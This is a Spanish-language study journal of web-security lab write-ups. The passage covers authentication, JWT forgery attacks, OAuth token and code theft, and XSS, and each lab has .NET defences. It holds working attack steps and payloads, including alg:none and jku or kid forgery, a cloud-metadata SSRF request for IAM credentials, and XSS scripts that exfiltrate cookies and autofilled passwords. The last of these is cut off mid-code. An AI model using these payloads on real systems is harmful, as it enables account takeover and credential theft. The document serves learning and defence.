  - current CORRECTO → pasa la validación → "New passwords do not match" (respuesta DISTINTA).
  Como los new no coinciden, la contraseña NO se cambia: solo detecto cuál es la correcta.
- **Detección:** ordenar por **longitud** → la fila que se desmarca con "New passwords do not match" lleva
  el current-password correcto. → `carlos / 159753`.
- **Por qué funciona (el fallo):** la función de cambio (a) revela con respuestas diferenciadas si el
  current-password es correcto, y (b) NO tiene rate limiting/lockout → brute-force sin tope. El "staying
  logged in" mantiene la sesión viva durante el ataque y la cuenta de carlos no se bloquea (no son logins).
- **Falso error (1h, lección recurrente):** primeras pasadas = todo "bien", sin señal, porque la SESIÓN
  había caducado. Estado muerto, no ausencia de vuln. Sesión fresca → apareció el oráculo. Misma familia
  que el RTF, los emails por caché y los 500: ante respuesta uniforme/sin señal, sospechar del entorno.
- **Credenciales:** `carlos / 159753`.
- **Defensa en .NET:**
  - Rate limiting / lockout en TODOS los endpoints que verifican contraseña, no solo el login (cambio de
    contraseña incluido).
  - Re-autenticación para acciones sensibles; contar intentos fallidos también aquí.
  - Mensajes y tiempos consistentes: no filtrar si el current-password era válido.

### 🏁🏁 MÓDULO COMPLETO: Authentication (14/14 labs)
- Password-based login (7) + MFA (3) + Other mechanisms (4+1). Authentication cerrado al 100%.
- Hilo conductor de todo el módulo: el servidor responde distinto según su estado interno, y las defensas
  (lockout, 2FA, tokens, rate limit) caen cuando su LÓGICA es rompible o cuando se construye sobre datos
  que controla el cliente. Y: robado un hash/token, las defensas de login dejan de importar.

<a id="mod-jwt"></a>

### 2026-11-08 (domingo) — JWT attacks · arranque del módulo

> Nuevo paradigma: **JWT (JSON Web Tokens)**. Prep de día libre (~2h): instalada la extensión
> **JWT Editor** en Burp (BApp store) + teoría + primer lab.

### Lab: JWT authentication bypass via unverified signature ✅ (Apprentice)
- **El bug:** el servidor usa un JWT como sesión pero **NO verifica la firma**. Un JWT tiene 3 partes
  (`header.payload.signature`); la firma es lo que garantiza que el payload no se ha alterado. Si no se
  valida, puedo cambiar el payload a mi antojo y el server se lo cree.
- **El ataque:**
  1. Login como wiener → el token de sesión es un JWT.
  2. Con **JWT Editor** cambio el claim **`sub`** de `wiener` a `administrator` (forjar identidad).
  3. Envío la petición a `/admin` con el token manipulado → aparece el panel de admin.
  4. Para borrar a carlos: en la MISMA petición (Repeater) cambio la ruta a
     `GET /admin/delete?username=carlos` con el token forjado → carlos borrado → lab resuelto.
- **Lo que más me costó (y la lección):** intenté entrar al panel haciendo clic en el menú "Admin Panel"
  del navegador → "access denied" dos veces. El navegador manda mi cookie REAL (sin tocar), por eso me
  deniega. El token forjado solo existe en MI petición de Repeater → **el ataque se hace desde la
  petición, no desde la pantalla.** Operar a nivel de request, no de UI.
- **Patrón madre, nuevo disfraz:** el servidor confía en un dato que controla el cliente (el payload del
  JWT) sin verificar su integridad (la firma). EXACTAMENTE lo mismo que la cookie `Admin=true` de Access
  Control o el `verify=carlos` del 2FA — ahora sobre un token que *parece* seguro por ir "firmado", pero
  cuya firma nadie comprueba.
- **Concepto JWT a fichar:** un JWT va **firmado, no cifrado** → el payload es legible por cualquiera
  (base64). La seguridad NO está en que el contenido sea secreto, sino en que la FIRMA impide alterarlo…
  si se valida.
- **Defensa en .NET:**
  - SIEMPRE validar la firma antes de confiar en NINGÚN claim: `TokenValidationParameters` con
    `ValidateIssuerSigningKey = true`, clave de firma correcta y algoritmo fijado. Nunca "decodificar sin
    verificar".
  - No meter secretos en el payload (es legible). Los claims de identidad/rol (`sub`, `role`) solo se
    creen DESPUÉS de validar la firma.
- **Herramienta nueva:** JWT Editor (extensión de Burp) — decodificar, editar claims y re-firmar JWTs.

### Lab: JWT authentication bypass via flawed signature verification ✅ (Apprentice)
- **El bug — el ataque `alg: none`:** el servidor SÍ comprueba firmas… pero respeta el campo `alg` del
  header del propio token. Poniendo `alg: none` le digo "este token no lleva firma, no la verifiques", y
  se lo cree. Es peor que ayer: ayer directamente no verificaba; hoy verifica, pero deja que el ATACANTE
  decida si hay que verificar.
- **El ataque:**
  1. Login como wiener → JWT de sesión.
  2. En el header del token, cambio `alg` a **`none`** y **borro la firma** (queda `header.payload.`).
  3. Cambio el claim `sub` a `administrator`.
  4. Petición a `/admin` → aparece el panel de admin.
  5. Modifico la petición a `GET /admin/delete?username=carlos` → carlos borrado → lab resuelto.
- **Patrón madre, aún más claro:** el servidor confía en un dato que controla el cliente —el campo `alg`—
  para decidir su PROPIA seguridad. El atacante controla el parámetro que dice "¿debo verificar?" → dice
  "none" → no verifica.
- **Concepto JWT a fichar:** `alg: none` es un algoritmo "legítimo" del estándar JWT (tokens sin firmar),
  para contextos donde la integridad ya está garantizada por otra vía. En autenticación es veneno: jamás
  debe aceptarse.
- **Defensa en .NET:**
  - **Allowlist explícita del algoritmo** esperado (p. ej. solo `RS256` o `HS256`) en
    `TokenValidationParameters` (`ValidAlgorithms`). **Rechazar `none` siempre.**
  - El servidor decide qué algoritmo es aceptable, NUNCA el header del token. No dejar que el token elija
    cómo se valida a sí mismo.
- **Continuidad:** mismos pasos de explotación que ayer (forjar `sub`, atacar desde la petición, no desde
  la UI); lo nuevo es el vector de bypass de la firma (`none` en vez de "no se verifica").

### 2026-11-10 (martes) — JWT attacks

### Lab: JWT authentication bypass via weak signing key ✅ (Practitioner)
- **El bug:** el servidor firma el JWT con HS256 pero usa un **secreto débil** (estaba en un diccionario
  conocido de secretos JWT). Aquí el server SÍ valida bien la firma → no vale `alg:none` ni ir sin firmar:
  hay que **conocer la clave** y firmar un token válido.
- **Crackeo offline del secreto (script propio en Python):**
  - HS256 = HMAC-SHA256. Firma = `HMAC-SHA256(header_b64 + "." + payload_b64, SECRETO)`. Por cada palabra
    del diccionario recalculo la firma y la comparo con la real; coincidencia = secreto.
  - **Secreto encontrado: `secret1`.**
  - Gotcha de código: faltaba `.digest()` → `hmac.new(...)` devuelve un OBJETO, no bytes; `.digest()` da
    los bytes crudos que `base64.urlsafe_b64encode` necesita. (object vs bytes.)
  - Gotcha conceptual: la firma JWT es **base64url SIN padding** (`-`/`_`, sin `=`), no base64 normal.
- **El paso nuevo (que no tenían los labs 1 y 2) — RE-FIRMAR:** con el secreto, generé un JWT nuevo con
  `sub: administrator` y lo **firmé con `secret1`** (clave simétrica en JWT Editor). El server lo verifica,
  la firma es válida (porque ahora tengo la clave) → me acepta como admin.
- **Ataque:** token forjado y firmado → `GET /admin/delete?username=carlos` → carlos borrado.
- **Diferencia con los labs previos:** allí la verificación estaba rota; aquí FUNCIONA, el fallo es la
  **clave débil**. Por eso hay que crackear y re-firmar, no solo manipular.
- **Herramienta — construir, no usar:** mi propio cracker en Python (hmac + hashlib + base64), evitando la
  fricción de hashcat en Mac. Diccionario pequeño → segundos. Mismo salto que en SQLi/2FA.
- **Defensa en .NET:**
  - Secreto HMAC **largo, aleatorio, alta entropía** (≥256 bits), nunca una palabra de diccionario; fuera
    del código, en secret manager / Key Vault.
  - Allowlist del algoritmo + validación de firma estricta (ya cubierto en labs previos).
  - Mejor aún: firma **asimétrica** (RS256) → el server firma con clave privada; nadie forja aunque tenga
    la pública.

### Lab: JWT authentication bypass via jwk header injection ✅ (Practitioner)
- **El bug:** el servidor usa firma asimétrica (RS256) pero confía en el parámetro **`jwk` del HEADER**
  del propio token para obtener la clave pública con la que verifica. Si me deja meter MI clave pública
  ahí, firmo con MI clave privada y el server valida contra la que yo le di → forjo lo que quiera.
- **El ataque (JWT Editor):**
  1. Genero un **par de claves RSA nuevo** (New RSA Key).
  2. Cambio `sub` a `administrator` en el PAYLOAD.
  3. **Attack → Embedded JWK:** incrusta mi clave PÚBLICA en el header `jwk` y **firma** el token con mi
     clave PRIVADA.
  4. El server lee el `jwk` del header, verifica la firma con esa clave pública, cuadra → me acepta.
  5. `GET /admin/delete?username=carlos` → carlos borrado → lab resuelto.
- **Patrón madre (como preví): confianza mal puesta en el header.** El servidor deja que el token le diga
  CON QUÉ CLAVE verificarse. Todo el sentido de la firma asimétrica (solo la privada del server puede
  firmar) se cae si el server acepta una clave que trae el atacante.
- **Vocabulario a fichar:** no se "cifra", se **FIRMA** (el JWT va firmado, no cifrado). El `jwk` va en el
  **HEADER**, el `sub` en el **PAYLOAD**. Firmo con mi privada; el server verifica con mi pública (la del jwk).
- **Defensa en .NET:**
  - NUNCA verificar con material de clave que viene en el token (`jwk`, `jku`, `kid`). El servidor usa
    SOLO su propio juego de claves pre-configurado y de confianza.
  - Ignorar / descartar el header `jwk`; el token no decide con qué clave se valida.
- **Herramienta:** JWT Editor → New RSA Key + Attack "Embedded JWK".

### 2026-11-11 (miércoles) — JWT attacks

### Lab: JWT authentication bypass via jku header injection ✅ (Practitioner)
- **El bug:** el servidor confía en el header **`jku`** (JWK Set URL) para ir a BUSCAR la clave pública con
  la que verifica — sin comprobar que la URL sea de confianza. Hospedo mi propio JWKS, apunto el `jku` ahí,
  firmo con mi privada → el server descarga MI clave y valida contra ella.
- **El ataque:**
  1. New RSA Key en JWT Editor; copio la pública como JWK.
  2. En el exploit server (`/jwks.json`) hospedo un **JWK Set**: `{"keys":[ <mi JWK pública> ]}`.
  3. En el token: header `jku` → URL de mi jwks.json; payload `sub` → administrator.
  4. **Firmo con mi privada** (al final) → `GET /admin/delete?username=carlos` → carlos borrado.
- **Lo que me costó (3 gotchas):**
  1. **No era una JWK suelta, sino un JWK SET.** Al principio hospedé la clave sola `{"kty":...,"n":...}`;
     el server la descargaba (200 en el log) pero no la encontraba, porque busca dentro de un array `keys`.
     Fix: envolver en `{"keys":[ ... ]}`.
  2. **El `kid` debe coincidir en los dos sitios:** header del token = JWK hospedada. El server usa el kid
     para elegir la clave del Set.
  3. **Orden:** editar jku/sub/kid PRIMERO y **firmar al final**; si firmas antes y luego editas, la firma
     deja de cuadrar.
- **Señal de que iba bien:** en el Access log del exploit vi al propio server del lab (`User-Agent:
  Java/21.0.1`) descargando mi `/jwks.json` con 200 → el `jku` funcionaba; el fallo estaba en la estructura
  del fichero, no en el jku.
- **Patrón madre, versión "fetch remoto":** como el `jwk` (el server confía en una clave que trae el
  atacante) pero PEOR — ya no incrusto la clave, le doy una **URL que yo controlo** y el server hace una
  petición de red a mi máquina para traerla.
- **Defensa en .NET:** NUNCA resolver la clave de verificación desde una URL/parámetro del token (`jku`,
  `jwk`, `kid`). Usar SOLO un JWKS de confianza pre-configurado (allowlist de emisor/URL). El token no
  decide de dónde sale la clave.

### 2026-11-13 a 11-15 · PAUSA (motivos personales)
  - Sin sesiones de JWT por motivos personales. Pausa, no ruptura de cadena: anunciada y retomada el 16.

### 2026-11-16 (lunes) — JWT attacks

### Lab: JWT authentication bypass via kid header path traversal ✅ (Practitioner)
- **El bug:** el header **`kid`** le dice al server QUÉ fichero de clave cargar. Si no sanea, puedo hacer
  **path traversal** y apuntarlo a un fichero cuyo contenido yo prediga.
- **El ataque:**
  1. `kid` → `../../../../../../../dev/null`. `/dev/null` existe siempre en Linux y devuelve **vacío**,
     así que la "clave" que lee el server es una cadena vacía.
  2. En JWT Editor: **New Symmetric Key** con `k` = cadena vacía (la clave vacía que casa con /dev/null).
  3. `sub` → administrator; firmo con esa clave vacía (HS256) → el server lee /dev/null (vacío), usa
     cadena vacía como clave HMAC, mi firma cuadra → acceso admin → borro a carlos.
- **Lo que me costó (lección madre, otra vez):** hice solo **3 saltos** `../` y no llegaba; la solución
  llevaba **7**. No sabes la profundidad del directorio de trabajo del server, así que **hay que pasarse
  de saltos**: los `../` de más, ya en la raíz `/`, son inofensivos. Mismo principio que el umbral del
  account lock (asumí 3, era 4): **ante un valor que no controlas, margen holgado, no el mínimo que creo.**
- **Patrón madre:** el server confía en el `kid` (dato del cliente) para localizar la clave de
  verificación → traversal + fichero predecible (/dev/null) → forjo.
- **Defensa en .NET:** el `kid` es una CLAVE DE BÚSQUEDA opaca en un keystore fijo, NUNCA una ruta de
  fichero. Allowlist de kids válidos; sanear contra path traversal; no permitir verificación simétrica con
  claves predecibles por el atacante.

### Lab: JWT authentication bypass via algorithm confusion ✅ (Expert)
- **El bug — algorithm confusion:** el server firma/verifica con **RS256** (asimétrico: privada firma,
  pública verifica). Pero el código elige el algoritmo según el `alg` del token y reutiliza el mismo
  material de clave. Si pongo `alg: HS256`, el server hace **HMAC-SHA256 usando su clave PÚBLICA como
  secreto** — y la pública es pública, así que yo también puedo calcular esa firma. La garantía asimétrica
  se cae porque la pública pasa a ser un secreto compartido.
- **El ataque:**
  1. Conseguir la clave pública del server: expuesta en el JWKS (`/jwks.json`).
  2. En JWT Editor: New RSA Key con esa JWK → importa la pública.
  3. **Attack → "HMAC Key Confusion"** (automatiza: PEM → base64 → clave simétrica con ese k).
  4. `alg` → HS256, `sub` → administrator; firmar con esa clave simétrica.
  5. `GET /admin/delete?username=carlos` → a la primera → carlos borrado.
- **Herramienta:** JWT Editor trae el ataque "HMAC Key Confusion" integrado → hace el PEM→base64→k por mí.
  (Manual también vale: Copy Public Key as PEM → Decoder base64 → k de una symmetric key.)
- **Patrón madre:** confianza en el `alg` del token (como `alg:none`) + reutilización del material de
  clave para dos algoritmos. El token no debe decidir CÓMO se valida.
- **Defensa en .NET:** fijar el algoritmo esperado (allowlist, p. ej. SOLO RS256) en
  `TokenValidationParameters.ValidAlgorithms`; rechazar HS256 cuando se espera RS256; NUNCA reutilizar el
  material de clave entre simétrico y asimétrico. La pública es para verificar RSA, jamás un secreto HMAC.

### 2026-11-17 (martes) — JWT attacks · cierre del módulo

### Lab: JWT authentication bypass via algorithm confusion with no exposed key ✅ (Expert)
- **Igual que el algorithm confusion de ayer, pero la clave pública NO está expuesta** → hay que DERIVARLA
  antes de atacar.
- **Derivar la pública (lo nuevo):** con dos JWT distintos firmados por el server se despejan los posibles
  valores del módulo `n` (técnica criptográfica). Herramienta `sig2n` vía Docker:
  `docker run --rm -it portswigger/sig2n "<token1>" "<token2>"` → candidatos de clave pública en base64
  (X.509 y PKCS1) + JWT de prueba.
- **El ataque (= ayer):** meto el **base64 X.509** como `k` de una clave simétrica en JWT Editor → `alg`
  HS256, `sub` administrator → firmo → `/admin/delete?username=carlos`. Se prueban los candidatos; solo el
  `n` correcto funciona.
- **El gotcha (lección madre, y esta la cacé YO SOLO):** las primeras keys daban errores raros que no
  cuadraban con el ataque → la **sesión del lab había caducado**. Estado muerto, no fallo del método.
  Repetí con tokens frescos → nuevas keys → la primera X.509 resolvió a la primera. *Ante errores que no
  encajan, sospechar del entorno/estado antes que del método.*
- **Tooling:** Docker (OrbStack) no necesita mi contenedor; `docker run <imagen>` crea el contenedor al
  vuelo y descarga la imagen solo.
- **Defensa en .NET:** misma que el algorithm confusion — allowlist del algoritmo (SOLO RS256), rechazar
  HS256, no reutilizar material de clave. Que la pública no esté expuesta NO es defensa (se deriva de dos
  firmas); la defensa real es fijar el algoritmo.

### 🏁🏁 MÓDULO COMPLETO: JWT attacks (8/8 labs)
- Bypass de firma (unverified · alg:none · weak key crackeado) + inyección de claves (jwk · jku · kid
  traversal) + algorithm confusion (con y sin clave expuesta).
- Hilo conductor: el server confía en lo que el TOKEN dice sobre sí mismo — su firma, su algoritmo (`alg`),
  de dónde sale su clave (`jwk`/`jku`/`kid`). La seguridad JWT depende de NO delegar esas decisiones en el
  token. Patrón madre en versión cripto.
- Herramientas al banco: JWT Editor, cracker HMAC propio en Python, sig2n (Docker).

<a id="mod-oauth"></a>

### 2026-11-18 (miércoles) — OAuth 2.0 · arranque del módulo

### Lab: Authentication bypass via OAuth implicit flow ✅ (Practitioner)
- **El bug:** en el implicit flow, tras el login social la app cliente hace un POST a su `/authenticate`
  con `email` + `username` + `token`. La app **confía en el email/username de ese POST** en vez de derivar
  la identidad DEL token validado. Cambiando esos campos me logueo como otro.
- **El ataque:**
  1. Login con wiener/peter por OAuth; observo todas las peticiones.
  2. Encuentro el POST a `/authenticate` con email + username + token.
  3. Sustituyo email y username por los de **carlos** (dejo el token tal cual — a la app le da igual que
     no corresponda).
  4. La app crea una **sesión de carlos** → uso esa cookie → entro como carlos → lab resuelto.
- **Patrón madre, en OAuth:** el cliente confía en un dato que controla el usuario (el email del POST) para
  decidir QUIÉN eres, en vez de en el token verificado. La identidad DEBE salir del token.
- **Concepto OAuth a fichar:** el **implicit flow** entrega el token directo al navegador y es propenso a
  esto; está **desaconsejado**. Lo moderno es **authorization code flow + PKCE**.
- **Defensa (cliente .NET):**
  - NUNCA fiarse de email/username enviados por el cliente en el paso de login. Derivar la identidad del
    **access token validado** (userinfo del proveedor con el token, o validar el id_token).
  - No usar implicit flow → authorization code + PKCE.

### 2026-11-21 (sábado) — OAuth 2.0

### Lab: Forced OAuth profile linking ✅ (Practitioner)
- **El bug:** la función de "vincular perfil social" NO lleva parámetro **`state`** → es CSRF-able. Fuerzo
  a la víctima a vincular MI cuenta social a SU cuenta de la app; luego entro con mi social y caigo en su cuenta.
- **El ataque:**
  1. Capturo un `GET /oauth-linking?code=<MI_CODE>` fresco y lo **DROP** (el code es de un solo uso).
  2. Exploit server: `<iframe src="https://LAB/oauth-linking?code=MI_CODE"></iframe>`.
  3. **Deliver to victim** (NO View) → el navegador del admin, logueado, completa la vinculación con mi code
     → mi social queda pegada a la cuenta del admin.
  4. Logout → "Log in with social" → entro como admin → resuelto.
- **Dos errores por no leer (fichados):**
  1. El propio lab te da las cuentas sociales; no me di cuenta y las busqué por otro lado.
  2. Faltaba **DROPear** la petición del code → sin eso el code se gasta y el exploit no vincula nada.
- **Patrón madre (CSRF):** falta el `state` → el flujo no verifica que la vinculación la inició el propio
  usuario. El "quién" de la vinculación = quién carga el iframe (por eso Deliver to victim, no View).
- **Defensa (.NET):** parámetro `state` (token CSRF ligado a la sesión) en TODO flujo OAuth, validado al
  volver; el endpoint de vinculación debe exigirlo.

### Lab: OAuth account hijacking via redirect_uri ✅ (Practitioner)
- **El bug:** el OAuth server NO valida estrictamente el `redirect_uri` → acepto cambiarlo a MI dominio.
  Así desvío el **código de autorización de la víctima a mi exploit server**, lo leo de mis logs y lo uso
  yo para entrar en su cuenta.
- **El ataque:**
  1. Exploit server: `<iframe src="https://OAUTH/auth?client_id=...&redirect_uri=https://MI-EXPLOIT&response_type=code&scope=openid%20profile%20email">`.
  2. **Deliver to victim** → el navegador del admin pide el /auth con mi redirect_uri → el OAuth server lo
     redirige a MI exploit server con `?code=<CODE_DEL_ADMIN>`.
  3. Leo el code en el **Access log** del exploit server.
  4. Replico ese code en el callback REAL: `https://APP/oauth-callback?code=<CODE_DEL_ADMIN>` → la app
     intercambia el code, obtiene el perfil del admin, me crea sesión de admin → resuelto.
- **Código ganador:** `De7wcmEYcJX_LBfYMAvf8JhQsbVeNRS1uLQg9b4tGMJ`.
- **El error (diferencia con el lab anterior):** pensé que era como el Forced linking (deliver → login
  automático), pero aquí el exploit solo HARVESTEA el code; el login final lo hago yo replicando el code.
  Además los logs tenían varios codes viejos de pruebas → el que funcionó fue el ÚLTIMO, fresco. Code de un
  solo uso: usar siempre el recién generado (estado muerto ≠ fallo del método).
- **Honestidad:** revisé la solución para ver cómo se MONTA el iframe (junior; sabía que iba por iframe pero
  no la sintaxis). El razonamiento —redirect_uri laxo → robar code → replicar— era mío.
- **Patrón madre:** el server confía en un `redirect_uri` que controla el atacante → entrega el código a
  donde diga el atacante.
- **Defensa (.NET):** **allowlist estricta de redirect_uri** (comparación exacta, no "empieza por"); el
  OAuth server solo redirige a URIs pre-registradas. Nunca aceptar un redirect_uri arbitrario del request.

### 2026-11-22 (domingo) — OAuth 2.0

### Lab: Stealing OAuth access tokens via an open redirect ✅ (Practitioner)
- **El bug — cadena de dos primitivas:** (1) open redirect en la app cliente (`/post/next?path=`) + (2)
  implicit flow (`response_type=token`), que devuelve el token en el **#fragmento**. Encadenadas = robo del
  access token del admin.
- **El ataque:**
  1. Confirmo el open redirect: `/post/next?path=https://exploit/` → 302 fuera del sitio.
  2. `redirect_uri` envenenado: `https://CLIENT/oauth-callback/../post/next?path=https://exploit/exploit`.
     El OAuth server valida que empieza por `/oauth-callback` (pasa), pero el navegador normaliza
     `/oauth-callback/../post/next` → `/post/next` (open redirect) → rebota a mi exploit con el token pegado.
  3. Exploit con JS de doble función: 1ª visita (sin #) → lanza el flujo OAuth; vuelta (con
     `#access_token=...`) → `location='/?'+hash` → el token cae en mi Access log como query.
  4. Deliver to victim → token del admin (user-agent `(Victim)`) en el log.
  5. Replico ese Bearer contra `GET /me` (userinfo) → perfil del admin → apikey.
- **Botín:** `sub=administrator`, apikey `7hy9Q1qDM9RpZ1kU6U4MCfQzYMGKn3Ta` → submit → resuelto.
- **Conceptos clave:**
  - El **fragmento `#`** sobrevive a las redirecciones pero NO se envía al servidor → hace falta JS para
    capturarlo (de ahí el script).
  - Un **Bearer token es "al portador"**: quien lo tiene, es. Robarlo = ser el admin sin contraseña.
  - **Encadenar primitivas:** un open redirect solo es poca cosa; + implicit flow = robo de cuenta.
- **Meta (lección de método):** pregunté "¿cómo llega la gente a estas conclusiones?" → no es probar todo a
  ciegas: modelo mental del flujo + catálogo de clases conocidas + encadenar + reps. Extraer el "patrón
  madre" cada lab ES construir ese catálogo.
- **Defensa (.NET):**
  - **No usar implicit flow** → authorization code + PKCE (el token no viaja por el navegador).
  - **Validación EXACTA del `redirect_uri`** (allowlist completa, no "empieza por"; normalizar antes de
    comparar para matar el `/../`).
  - Eliminar open redirects: no redirigir a URLs arbitrarias sacadas de un parámetro.
 
### 2026-11-23 (lunes) — OAuth 2.0

### Lab: Stealing OAuth access tokens via a proxy page ✅ (Expert)
- **Hermano del lab de ayer:** mismo objetivo (robar el Bearer del admin), pero la validación del
  `redirect_uri` es más estricta y no hay open redirect directo → el token sale por una **"proxy page"** vía
  `postMessage`.
- **La proxy page:** `/post/comment/comment-form` (se carga en iframe) hace al cargar:
  `parent.postMessage({type:'onload', data: window.location.href}, '*')` → manda la URL COMPLETA (con
  `#fragmento`) al padre, con **`'*'`** (cualquier origen). Ese comodín es el fallo.
- **El ataque (dos piezas encadenadas):**
  1. Reutilizo el `/oauth-callback/../post/comment/comment-form` de ayer (pasa la validación, normaliza al
     comment-form) → el token aterriza en el fragmento de la proxy page.
  2. Mi exploit la embebe en un iframe + listener `window.addEventListener('message', ...)` que captura
     `e.data.data` (el href con el token) y lo exfiltra a mi log con `new Image().src`.
  3. Deliver to victim → token del admin (user-agent `(Victim)`) en el log.
- **Token robado:** `aOrdklRAa9E2Oofx1kiR8UuqovbFhE2kRBToqIj_nnU` → Bearer contra `GET /me` → apikey del
  admin → Submit solution.
- **Concepto nuevo — web messaging (`postMessage`):** una ventana manda datos a otra. Si el emisor usa
  `targetOrigin = '*'` (o el receptor no valida `e.origin`), cualquier página que la embeba lee el mensaje.
  Aquí filtra el token entero.
- **Defensa (.NET / front):**
  - NUNCA `postMessage` con `targetOrigin = '*'` para datos sensibles; especificar el origen exacto.
  - En el receptor, validar `event.origin` antes de confiar en `event.data`.
  - Y lo de siempre: no implicit flow (code + PKCE), validación exacta del `redirect_uri` (normalizar para
    matar el `/../`).

### 2026-11-26 (jueves) — OAuth 2.0 · cierre del módulo

### Lab: SSRF via OpenID dynamic client registration ✅ (Expert)
- **El bug:** el OAuth server soporta **dynamic client registration** (`/reg`): cualquiera registra un
  cliente con metadatos, incluido `logo_uri` — una URL que el server **descarga**. Sin validar el destino → SSRF.
- **El ataque (2 peticiones al oauth-server):**
  1. `POST /reg` con `logo_uri: http://169.254.169.254/latest/meta-data/iam/security-credentials/admin/`
     → 201 + `client_id`.
  2. `GET /client/CLIENT_ID/logo` → el server descarga el metadata **desde dentro** y lo devuelve en el
     cuerpo (no es imagen: son las credenciales IAM en JSON).
- **Botín:** `SecretAccessKey = ekm2OOekm2...[redactado]` → Submit → resuelto.
- **Concepto nuevo — SSRF contra cloud metadata:** `169.254.169.254` = IP link-local del servicio de
  metadatos (AWS IMDS). Solo responde DESDE DENTRO de la instancia → yo no la alcanzo ("Host is down" en mi
  navegador), pero el server sí. Accedo a algo invisible desde fuera y saco credenciales. Puente directo a mi
  rama **cloud/DevSecOps**.
- **Collaborator NO hace falta** (Community vale): las credenciales vuelven directas en `/client/ID/logo`.
- **La odisea (2 días) — lección madre PURA:** horas de 500 en TODO, incluido el `/.well-known/openid-configuration`
  (endpoint público que SIEMPRE debería dar 200) + hosts de oauth-server caducados en Repeater. Un writeup
  externo confirmó que mi método era correcto → cada 500 era 100% infra/estado muerto. Se resolvió al conseguir
  una instancia sana (config 200) y reapuntar al oauth-server actual (su ID es distinto del blog).
- **Defensa (.NET / cloud):**
  - NUNCA descargar URLs de metadatos de registro controlados por el cliente (`logo_uri`, `jwks_uri`…) sin
    allowlist estricta de destinos.
  - Bloquear a nivel de red la salida del server a direcciones internas/link-local (169.254.169.254, rangos privados).
  - En AWS, **IMDSv2** (requiere token → mata el SSRF ingenuo). Rol IAM con mínimo privilegio.

### 🏁🏁 MÓDULO COMPLETO: OAuth 2.0 (6/6 labs)
- implicit flow bypass · forced profile linking (CSRF, falta `state`) · account hijacking via redirect_uri ·
  stealing tokens via open redirect · via proxy page (postMessage `*`) · SSRF via dynamic client registration.
- Hilo conductor: el flujo OAuth confía en parámetros/URLs que controla el cliente (`redirect_uri`, `logo_uri`,
  el email del POST, el host del enlace, la clave que verifica) y se rompe cuando no los valida contra una
  allowlist. Patrón madre en versión "flujo distribuido".

<a id="mod-xss"></a>

### 2026-11-28 (sábado) — XSS · arranque del módulo

### Lab: Reflected XSS into HTML context with nothing encoded ✅ (Apprentice)
- **Concepto — XSS reflejado:** mi input (parámetro `search`) se refleja en el HTML de la respuesta SIN
  codificar → inyecto `<script>` y se ejecuta en el navegador de quien abra esa URL.
- **Contexto:** HTML body, sin encoding → el caso más simple: la etiqueta `<script>` directa.
- **Payload:** `<script>alert("campo")</script>` en `?search=` → salta el alert.
- **Gotcha:** al principio no iba; lo atribuí al `;` final. (Matiz: en un bloque `<script>` el `;` es
  OPCIONAL por ASI, así que el culpable real fue otro detalle. Pero la lección vale: un carácter mal rompe
  el payload, igual que las comillas tipográficas del SQLi.)
- **Defensa (.NET):** el server devuelve input sin codificar en el HTML. Fix: **output encoding contextual**
  (`<`→`&lt;`). Razor lo hace solo con `@variable`; el peligro es `@Html.Raw()`. Capa extra: CSP.

### Lab: Exploiting cross-site scripting to steal cookies ✅ (Practitioner)
- **Concepto:** stored XSS en los comentarios → lo exploto para **robar la cookie de sesión del admin** y
  hacer hijacking. XSS deja de ser `alert(1)`: el impacto real es llevarte la sesión de otro.
- **Método sin Collaborator ni exploit server (la "alternative solution": XSS → CSRF):** mi comentario lleva
  un script que, al cargarlo la víctima, **autopostea un comentario nuevo con SU propia `document.cookie`**.
  Luego leo esa cookie del comentario público.
  - Payload: al `DOMContentLoaded`, saca el token CSRF del form (`getElementsByName('csrf')[0].value`), monta
    un FormData con `comment = document.cookie`, y hace `fetch POST /post/comment`. Es XSS **ejecutando un
    CSRF** (mismo-origen → puede leer el token y postear).
- **Botín:** `session=6tcMJ7tX39n0W9r6595H5YbAcGiSfuWg` → lo pongo en la cookie en Burp Repeater → resuelto.
- **Gotcha que me costó (y cacé):** primero capturé por webhook.site MI PROPIA cookie (IP de Palma, UA de mi
  Mac) en vez de la del bot. Lección: **verifica de QUIÉN es la cookie** por IP/user-agent antes de usarla
  (como el `(Victim)` de OAuth).
- **Honestidad:** me informé por internet para el payload (adaptado de un writeup) — la técnica de sacar el
  CSRF y postear no se deduce en día 1. El concepto (robar cookie vía XSS) sí lo tenía.
- **Defensa (.NET) — fina:**
  - **`HttpOnly` en la cookie de sesión** → aunque haya XSS, `document.cookie` no la ve. Defensa clave.
  - Prevenir el XSS de raíz: **output encoding** al pintar el comentario.
  - El **token CSRF NO protege** aquí: el XSS corre en el navegador de la víctima, mismo-origen → lee el
    token igual. Contra XSS, la defensa es evitar el XSS + HttpOnly, no el token CSRF.
  - Capa extra: CSP.
 
### 2026-11-30 (lunes) — XSS

### Lab: Stored XSS into HTML context with nothing encoded ✅ (Apprentice)
- **Concepto — XSS almacenado (stored):** el payload se **guarda en el servidor** (en el comentario del
  post) y se ejecuta para **TODO el que visite la página**, no solo quien abra una URL trucada.
- **Payload:** `<script>alert("cazado")</script>` en el comentario → se guarda → salta al cargar el post.
- **Reflected vs Stored (la diferencia clave):** el reflejado necesita que la víctima **haga clic** en un
  enlace que tú le pasas; el almacenado solo necesita que **visite la página normal**. Por eso el stored es
  **más grave**: persistente y afecta a todos los visitantes.
- **Contexto:** HTML body, sin encoding → inyección directa de `<script>`.
- **Defensa (.NET):** misma raíz que el reflejado — **output encoding** al pintar el comentario (`@variable`
  en Razor codifica; nunca `@Html.Raw()` sobre input de usuario). Clave: codificar **al mostrar**, no solo al
  guardar (el mismo dato puede ir a contextos distintos). Capa extra: CSP.

###  2026-12-01 — Lab: Exploiting cross-site scripting to capture passwords
**Módulo:** XSS · **Tipo:** Stored · **Contexto:** HTML body · **Defensa:** ninguna

**Objetivo:** robar las credenciales que el gestor de contraseñas del navegador de
la víctima autorrellena, sin Burp Collaborator (vía alternativa XSS → CSRF).

**Idea clave:** inyectar en un comentario unos campos que imiten el formulario de
login. El password manager del bot los autorrellena (usuario + contraseña). Un
`onchange` en el campo password detecta el autorrelleno, lee ambos valores y los
exfiltra con un self-POST al endpoint de comentarios del propio sitio, reutilizando
el token csrf.

**Payload:**
~~~html
<input type="text" name="username">
<input type="password" name="password" onchange="hax()">
<script>
function hax() {
  var token    = document.getElementsByName('csrf')[0].value;
  var username = document.getElementsByName('username')[0].value;
  var password = document.getElementsByName('password')[0].value;
  var data = new FormData();
  data.append('csrf', token);
  data.append('postId', 9);
  data.append('comment', `${username} : ${password}`);
  data.append('name', 'victim');
  data.append('email', 'z3nsh3ll@googlemail.com');
